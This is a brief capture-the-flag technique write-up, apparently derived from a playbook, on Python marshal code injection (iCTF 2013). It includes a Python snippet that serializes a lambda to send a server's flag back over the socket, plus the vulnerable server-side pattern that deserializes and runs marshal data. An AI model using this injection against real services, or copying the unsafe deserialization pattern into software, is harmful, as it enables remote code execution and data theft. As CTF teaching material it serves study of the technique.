# CTF Misc - Games, VMs & Constraint Solving (Part 3) - Python Marshal Code Injection (iCTF 2013)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FBF8118E20041AB8`
> Repository: ljagiello/ctf-skills
> Original path: ctf-misc/games-and-vms-3.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/games-and-vms-3.md#python-marshal-code-injection-ictf-2013
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Server deserializes base64-encoded marshal data and executes it as a Python function. Inject arbitrary code via serialized function code objects.

## Concept

Apply the documented Python Marshal Code Injection (iCTF 2013) technique when a challenge shows the same pattern.

## Objective

Apply the documented Python Marshal Code Injection (iCTF 2013) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Server deserializes base64-encoded marshal data and executes it as a Python function. Inject arbitrary code via serialized function code objects.
- Python Marshal Code Injection (iCTF 2013)

## Tools

python

## Phases

### analysis: Recognize Python Marshal Code Injection (iCTF 2013)

Server deserializes base64-encoded marshal data and executes it as a Python function. Inject arbitrary code via serialized function code objects.

### exploitation: Python Marshal Code Injection (iCTF 2013)

Apply the documented python marshal code injection (ictf 2013) technique with challenge-specific parameters and inspect the result.

```python
import marshal, types, base64

# Craft payload function that exfiltrates data over the socket
payload = lambda sock: sock.send(globals()['flag'].encode())

# Serialize the function's code object
serialized = base64.b64encode(marshal.dumps(payload.__code__)).decode()

# Server-side execution pattern:
# func = types.FunctionType(marshal.loads(base64.b64decode(data)), globals())
# func(client_socket)
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-misc/games-and-vms-3.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/games-and-vms-3.md#python-marshal-code-injection-ictf-2013

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
